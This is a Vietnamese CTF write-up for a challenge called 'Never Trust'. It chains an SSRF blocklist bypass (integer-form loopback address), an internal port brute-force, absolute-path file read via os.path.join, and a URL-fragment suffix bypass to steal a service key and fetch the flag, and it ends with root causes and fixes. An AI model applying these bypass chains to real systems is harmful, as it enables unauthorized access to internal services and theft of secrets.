# Never Trust — Writeup

## Tóm tắt

Challenge có một gateway public và một internal service chỉ lắng nghe trên loopback.

Mục tiêu là lấy flag từ internal service. Chain khai thác:

1. Bypass SSRF blocklist bằng địa chỉ IPv4 dạng số nguyên.
2. Brute-force cổng internal trong khoảng 9000–9999.
3. Đọc runtime/ops.json bằng absolute path injection ở endpoint /assets.
4. Lấy service_key và admin_prefix.
5. Dùng fragment # để vô hiệu hóa hậu tố /rest/api/2/myself mà gateway tự nối.
6. Gọi endpoint export để lấy one-time ticket.
7. Gọi endpoint download để nhận flag.

Script solve hoàn chỉnh: [solve.py](solve.py).

## 1. Kiến trúc

Gateway public nằm trong app.py và có các route:

~~~text
GET /
GET /assets?name=...
GET /api/query
~~~

Internal service nằm trong internal.py và bind vào:

~~~text
127.0.0.1:<random-port>
~~~

Port được chọn bằng:

~~~python
PORT = int(os.environ.get("INTERNAL_PORT", random.randint(9000, 9999)))
~~~

Internal service có ba endpoint chính:

~~~text
/rest/api/2/myself
<ADMIN_PREFIX>/audit/export
<ADMIN_PREFIX>/audit/download?ticket=...
~~~

Flag được truyền qua stdin cho internal.py nên không có file flag để đọc trực tiếp.

## 2. SSRF filter

Gateway dùng blocklist:

~~~python
BLOCKLIST = (
    "localhost",
    "127",
    "0.0.0.0",
    "::1",
    "169.254",
    "10.",
    "192.168.",
    "172.16.",
)
~~~

Hàm kiểm tra chỉ tìm substring trong hostname:

~~~python
def host_is_blocked(host: str) -> bool:
    h = host.lower()
    return any(item in h for item in BLOCKLIST)
~~~

Địa chỉ loopback 127.0.0.1 có dạng số nguyên:

~~~text
2130706433 == 127.0.0.1
~~~

Chuỗi 2130706433 không chứa 127 nên không bị chặn. Tuy nhiên urllib vẫn phân giải nó thành 127.0.0.1.

Payload SSRF cơ bản:

~~~text
http://2130706433:<port>
~~~

## 3. Tìm port internal

Gateway tự nối endpoint:

~~~python
target = url.rstrip("/") + "/rest/api/2/myself"
~~~

Internal service trả accountId mà không yêu cầu token:

~~~python
if path == "/rest/api/2/myself":
    return self.send_json(
        200,
        {"accountId": "svc-internal", "role": "service"}
    )
~~~

Do đó solve.py thử toàn bộ port:

~~~python
for port in range(9000, 10000):
    data = get(
        f"{BASE}/api/query",
        {
            "X-Amazhip-Url": f"http://2130706433:{port}",
            "X-Amazhip-Token": "a",
        },
    )
    if "accountId" in data:
        break
~~~

Port sai thường dẫn tới upstream status 502. Port đúng tạo upstream body có accountId.

Gateway luôn trả HTTP 200 cho wrapper /api/query, kể cả khi upstream lỗi. Vì vậy phải kiểm tra nội dung upstream_body.

## 4. Đọc runtime/ops.json

Endpoint /assets xử lý tên file:

~~~python
raw_query = urlparse(self.path).query
if ".." in raw_query:
    return self.send_json(400, {"error": "bad asset name"})

name = parse_qs(raw_query).get("name", [""])[0]
full = os.path.normpath(os.path.join(ASSETS_DIR, name))
~~~

Ý định là giới hạn file trong ASSETS_DIR. Lỗi nằm ở os.path.join: nếu name là absolute path thì thư mục phía trước bị bỏ qua:

~~~python
os.path.join(
    "/srv/challenge/web/assets",
    "/srv/challenge/runtime/ops.json"
)
# /srv/challenge/runtime/ops.json
~~~

Request:

~~~http
GET /assets?name=/srv/challenge/runtime/ops.json
~~~

trả về:

~~~json
{
  "service_key": "ops-...",
  "admin_prefix": "/ops/v2/..."
}
~~~

Đây là arbitrary file read do code không kiểm tra candidate sau normalize có còn nằm dưới ASSETS_DIR hay không.

Trong solve.py:

~~~python
ops = json.loads(
    get(f"{BASE}/assets?name=/srv/challenge/runtime/ops.json")
)
key = ops["service_key"]
prefix = ops["admin_prefix"]
~~~

## 5. Bypass hậu tố bằng fragment

Gateway luôn nối /rest/api/2/myself:

~~~python
target = url.rstrip("/") + "/rest/api/2/myself"
~~~

Nếu gửi URL export bình thường:

~~~text
http://2130706433:PORT/PREFIX/audit/export
~~~

gateway sẽ gọi:

~~~text
/PREFIX/audit/export/rest/api/2/myself
~~~

Internal service trả 404.

Dùng URL có fragment:

~~~text
http://2130706433:PORT/PREFIX/audit/export#
~~~

Gateway tạo URL có dạng:

~~~text
/PREFIX/audit/export#/rest/api/2/myself
~~~

Phần sau # là fragment và không được gửi trong HTTP request. Internal service thực tế nhận:

~~~text
/PREFIX/audit/export
~~~

Vì vậy request export trong solve.py có dấu # ở cuối:

~~~python
"X-Amazhip-Url":
    f"http://2130706433:{port}{prefix}/audit/export#"
~~~

Kỹ thuật tương tự được dùng cho endpoint download.

## 6. Lấy service ticket

Export endpoint yêu cầu Bearer token đúng bằng service key:

~~~python
auth = self.headers.get("Authorization", "")
token = auth[len("Bearer "):] if auth.startswith("Bearer ") else ""

if token != SERVICE_KEY:
    return self.send_json(401, {"error": "service key required"})
~~~

Gateway chuyển header token thành:

~~~http
Authorization: Bearer ops-...
~~~

Nếu token đúng, internal service tạo ticket:

~~~python
ticket = secrets.token_hex(8)
with _tickets_lock:
    _tickets.add(ticket)
~~~

Response:

~~~json
{
  "export": "audit-2026-11",
  "download": "/ops/v2/.../audit/download?ticket=..."
}
~~~

Gateway bọc upstream body vào JSON ngoài nên solve.py parse hai lần:

~~~python
export = json.loads(
    json.loads(
        get(...)
    )["upstream_body"]
)
~~~

Lấy ticket từ URL download:

~~~python
ticket = export["download"].split("ticket=")[1]
~~~

## 7. Download flag

Gọi endpoint download với ticket và fragment:

~~~python
"X-Amazhip-Url":
    f"http://2130706433:{port}"
    f"{prefix}/audit/download?ticket={ticket}#"
~~~

Internal service kiểm tra ticket:

~~~python
ticket = query.get("ticket", [""])[0]

with _tickets_lock:
    valid = ticket in _tickets
    _tickets.discard(ticket)
~~~

Ticket bị xóa ngay sau khi kiểm tra, nên chỉ dùng được một lần.

Nếu hợp lệ, response chứa flag:

~~~json
{
  "export": "audit-2026-11",
  "flag": "..."
}
~~~

solve.py in flag:

~~~python
print(download["flag"])
~~~

## 8. Luồng khai thác

~~~text
/api/query
  -> SSRF tới http://2130706433:<port>
  -> brute-force port qua /rest/api/2/myself

/assets?name=/srv/challenge/runtime/ops.json
  -> arbitrary file read
  -> lấy service_key và admin_prefix

/api/query với URL .../audit/export#
  -> fragment bypass hậu tố
  -> lấy one-time ticket

/api/query với URL .../audit/download?ticket=...#
  -> nhận flag
~~~

## 9. Root cause

### SSRF filter yếu

Blocklist kiểm tra chuỗi hostname thay vì canonicalize địa chỉ IP. Biểu diễn số nguyên của loopback vượt qua kiểm tra.

### Absolute path injection

Tên file được ghép bằng os.path.join nhưng không kiểm tra path cuối cùng có còn thuộc ASSETS_DIR hay không.

### Fragment injection

Gateway nối hậu tố cố định vào URL do người dùng cung cấp nhưng không loại bỏ fragment. Fragment làm phần hậu tố bị loại khỏi HTTP request.

### Lộ secret runtime

ops.json chứa service_key và admin_prefix trong thư mục mà endpoint /assets có thể đọc được bằng absolute path.

## 10. Cách sửa

- Parse IP bằng thư viện ipaddress sau DNS resolution.
- Chặn loopback, private, link-local, metadata và các dải nội bộ.
- Chỉ cho phép host/port nằm trong allowlist.
- Resolve asset path rồi kiểm tra nó vẫn nằm dưới thư mục asset.
- Từ chối URL có fragment trước khi nối path.
- Không lưu secret nhạy cảm trong thư mục có thể bị file reader truy cập.
- Không trả upstream body nguyên văn nếu không cần thiết.

## Kết luận

SSRF cho phép gateway truy cập internal service. Absolute path injection làm lộ service key và admin prefix. Fragment injection cho phép gọi export/download dù gateway cố định hậu tố /rest/api/2/myself. Ghép các lỗi này đủ để lấy ticket một lần và tải flag.


